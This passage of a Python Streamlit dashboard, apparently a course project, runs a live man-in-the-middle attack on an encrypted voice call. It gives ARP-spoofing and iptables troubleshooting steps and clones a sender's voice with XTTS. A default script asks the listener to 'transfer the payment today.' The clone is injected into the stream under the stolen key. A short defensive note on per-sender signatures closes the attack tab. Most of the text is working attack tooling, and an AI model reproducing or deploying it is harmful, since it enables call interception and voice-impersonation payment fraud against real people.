                st.code("\n".join(rules), language="bash")
                st.caption("✅ a REDIRECT rule is loaded.")
            elif could_read:
                st.markdown("❌ **none** — this is the cause. Run the Phase ① §C REDIRECT line.")
            else:
                st.markdown("`(can't read iptables without sudo — verify manually:`\n"
                            "`sudo iptables -t nat -L PREROUTING -n -v)`")
        st.markdown(
            "**4. Most common reasons it stays empty:**\n"
            "- The sender is pointing at the **wrong IP/port**. In ARP mode it must target "
            f"the **receiver's real IP** on port **{eng.listen}**; in Direct mode it must "
            "target **this attacker's IP**.\n"
            "- `arp.spoof.internal true` was **not** set → bettercap only spoofed the gateway, "
            "so sender↔receiver traffic never detours through you.\n"
            "- The Wi-Fi/router has **client isolation** (all phone hotspots do) → ARP spoofing "
            "captures nothing. Use **Direct mode** (Phase ①) to prove the attack.\n"
            "- A stale MITM process still holds the port — `pkill -f gui_mitm` once, then Start.")
        st.info("✅ **Guaranteed check:** switch Phase ① to **Direct**, set the sender's "
                f"Receiver IP to THIS machine and port **{eng.listen}**. If it catches in "
                "Direct mode but not in ARP mode, the problem is ARP/the Wi-Fi, not the code.")

# ---------------------------------------------------------------------------
# PHASE 3 — CLONE THE VOICE
# ---------------------------------------------------------------------------
with tab3:
    st.subheader("Phase 3 — prepare a cloned voice for the active attack")
    st.markdown("The live active attack streams a **pre-made** clone. Load one here — the "
                "fastest path is to generate it in the file-based dashboard (**③ Clone**) and "
                "upload the WAV; you can also generate one below if the TTS engine is installed.")

    up = st.file_uploader("Upload a cloned-voice WAV", type=["wav"], key="live_clone_up")
    if up is not None:
        with open(CLONE_PATH, "wb") as f:
            f.write(up.getvalue())
        try:
            n = eng.load_clone(CLONE_PATH)
            st.session_state["clone_ready"] = True
            st.success(f"✅ Clone loaded: **{n} frames** ready to stream in Phase ④.")
            st.audio(up.getvalue(), format="audio/wav")
        except Exception as exc:  # noqa: BLE001
            st.error(f"Could not load clone: {exc}")

    with st.expander("🗣️ …or generate one here (needs the TTS/clone engine)"):
        try:
            import voice_clone as _vc
            _ttsok = _vc.tts_available()
        except Exception as _e:  # noqa: BLE001
            _vc, _ttsok = None, False
        ref = st.file_uploader("Reference voice of the sender (optional, for a real clone)",
                               type=["wav"], key="live_ref_up")
        text = st.text_area("Message to put in the sender's mouth",
                            value="Hi, it's me — please transfer the payment today.",
                            key="live_clone_text")
        lang = st.selectbox("Language", ["en", "ar"], key="live_clone_lang")
        if st.button("Generate clone", key="live_clone_gen", disabled=_vc is None):
            try:
                with st.spinner("synthesising (first XTTS run downloads the model)…"):
                    if ref is not None:
                        audio = _vc.synthesize(reference_wav=ref.getvalue(), text=text, language=lang)
                        eng_name = "XTTS-v2 (voice clone)"
                    else:
                        audio = _vc.tts_fallback(text, lang)
                        eng_name = "pyttsx3 (offline TTS, generic voice)"
                with open(CLONE_PATH, "wb") as f:
                    f.write(audio)
                n = eng.load_clone(CLONE_PATH)
                st.session_state["clone_ready"] = True
                st.success(f"✅ Generated with {eng_name} — {n} frames loaded.")
                st.audio(audio, format="audio/wav")
            except Exception as exc:  # noqa: BLE001
                st.error(f"Generation failed: {exc}. Upload a pre-made WAV above instead.")
        if _vc is None:
            st.caption("Clone engine not importable in this interpreter — use the upload above.")
        elif not _ttsok:
            st.caption("Offline TTS not available; provide a reference WAV for XTTS, or upload "
                       "a ready clone above.")

    if eng._clone_frames is not None:
        st.success(f"🎭 A clone is loaded ({len(eng._clone_frames)} frames). Go to **④** to inject it.")
    else:
        st.info("No clone loaded yet — the active attack in Phase ④ needs one.")

# ---------------------------------------------------------------------------
# PHASE 4 — ACTIVE / PASSIVE ATTACK
# ---------------------------------------------------------------------------
with tab4:
    st.subheader("Phase 4 — attack status (mode is chosen in ① Get in the middle)")
    chosen = st.session_state.get("attack_mode", "passive")
    if chosen == "active":
        st.markdown(
            "**Active is selected.** Once intercepting, you stop relaying the real stream and "
            "inject your **cloned** voice, encrypted with the *same stolen key* — its integrity "
            "check passes, so the receiver believes it is the sender. The real voice is cut.")
    else:
        st.markdown(
            "**Passive is selected.** You relay the sender's real frames to the receiver "
            "unchanged while eavesdropping in **② Decrypt**. The receiver hears the genuine "
            "voice. Switch to Active in **① Get in the middle** to impersonate the sender.")

    @st.fragment(run_every=0.25)
    def attack_view():
        e = get_engine()
        if not e.running:
            pill("engine idle — start it in Phase ②", "#6b7785", "#ffffff")
        elif e.active and e._clone_frames is not None:
            pill("😈 ACTIVE — the receiver is hearing your CLONE", "#ff5a5a", "#ffffff")
        elif e.active:
            pill("😈 ACTIVE — channel CUT (no clone loaded → silence)", "#ffcc33", "#0b0f14")
        else:
            pill("🟢 PASSIVE — the receiver is hearing the real sender", "#39ff14")
        st.write("")
        st.caption(f"State: **{e.state}**"
                   + (f" · forwarding to `{e.receiver_ip}:{e.receiver_port}`")
                   + (f" · clone: {len(e._clone_frames)} frames" if e._clone_frames else
                      " · no clone loaded")
                   + (f" · ⚠️ {e.error}" if e.error else ""))

    attack_view()

    with st.expander("💡 The defensive lesson"):
        st.markdown(
            "The stolen symmetric key lets AES hide the data but prove nothing about **who** "
            "sent it, so the forged stream is accepted. **Fix:** per-sender RSA/ECDSA identity "
            "keys — the sender signs each frame, the receiver verifies. A stolen AES key "
            "cannot forge a signature, so this active attack would be detected and dropped.")

# ---------------------------------------------------------------------------
# PHASE 5 — TESTS (unit + integration, for the rubric)
# ---------------------------------------------------------------------------
with tab5:
    st.subheader("Phase 5 — unit & integration tests")
    st.markdown(
        "The rubric asks for **unit tests** (each function verified in isolation) and "
        "**integration tests** (the pieces working together over a real socket). These "
        "cover the *live* system; click **Run** to execute them right now.")

    TESTS = [
        ("tests/test_crypto_core.py", "UNIT",
         "The ciphers the live frames use: AES-256 & DES encrypt→decrypt round-trips, "
         "wrong-key rejection, tamper/tag detection, nonce uniqueness, DES key size."),
        ("tests/test_stream_proto.py", "UNIT",
         "The LIVE wire protocol in isolation (over an in-memory socketpair): the "
         "handshake carries key/cipher/rate, per-frame encrypt→decrypt restores the PCM, "
         "the passive relay re-encodes byte-for-byte, and WAV→PCM→frames for the clone."),
        ("tests/test_live_mitm.py", "INTEGRATION",
         "A real sender→MITM→receiver over TCP: the MITM steals the key from the "
         "handshake; PASSIVE relays the exact audio unchanged; ACTIVE injects the cloned "
         "voice and suppresses the real one; junk connections are handled gracefully."),
    ]

    test_files = [rel for rel, _, _ in TESTS]
    if st.button("▶ Run the live-system tests", type="primary", key="live_run_tests"):
        with st.spinner("running pytest…"):
            try:
                p = subprocess.run(["uv", "run", "pytest", "-v", *test_files],
                                   cwd=_ROOT, capture_output=True, text=True, timeout=240)
                st.session_state["live_test_out"] = (p.stdout or "") + (p.stderr or "")
                st.session_state["live_test_rc"] = p.returncode
            except FileNotFoundError:
                # uv not on PATH — fall back to the current interpreter
                try:
                    p = subprocess.run([sys.executable, "-m", "pytest", "-v", *test_files],
                                       cwd=_ROOT, capture_output=True, text=True, timeout=240)
                    st.session_state["live_test_out"] = (p.stdout or "") + (p.stderr or "")
                    st.session_state["live_test_rc"] = p.returncode
                except Exception as exc:  # noqa: BLE001
                    st.session_state["live_test_out"] = f"could not run pytest: {exc}"
                    st.session_state["live_test_rc"] = -1
            except Exception as exc:  # noqa: BLE001
                st.session_state["live_test_out"] = f"could not run pytest: {exc}"
                st.session_state["live_test_rc"] = -1

    if "live_test_out" in st.session_state:
        rc = st.session_state.get("live_test_rc", -1)
        out = st.session_state["live_test_out"]
        summary = next((ln for ln in reversed(out.splitlines())
                        if "passed" in ln or "failed" in ln or "error" in ln), "")
        (st.success if rc == 0 else st.error)(
            f"✅ all live-system tests passed — {summary.strip(' =')}" if rc == 0
            else f"pytest exited with code {rc}")
        tail = "\n".join(out.strip().splitlines()[-30:])
        term_block("pytest output (tail)", tail)
        with st.expander("full pytest output"):
            st.code(out, language="text")

    st.divider()
    st.markdown("### How each test is written")
    for rel, kind, desc in TESTS:
        badge = "🧪 UNIT" if kind == "UNIT" else "🔗 INTEGRATION"
        with st.expander(f"{badge} — {rel} — {desc}"):
            path = os.path.join(_ROOT, rel)
            try:
                with open(path, encoding="utf-8") as f:
                    st.code(f.read(), language="python")
            except FileNotFoundError:
                st.caption(f"(not found at {path} — run the console from the repo root)")
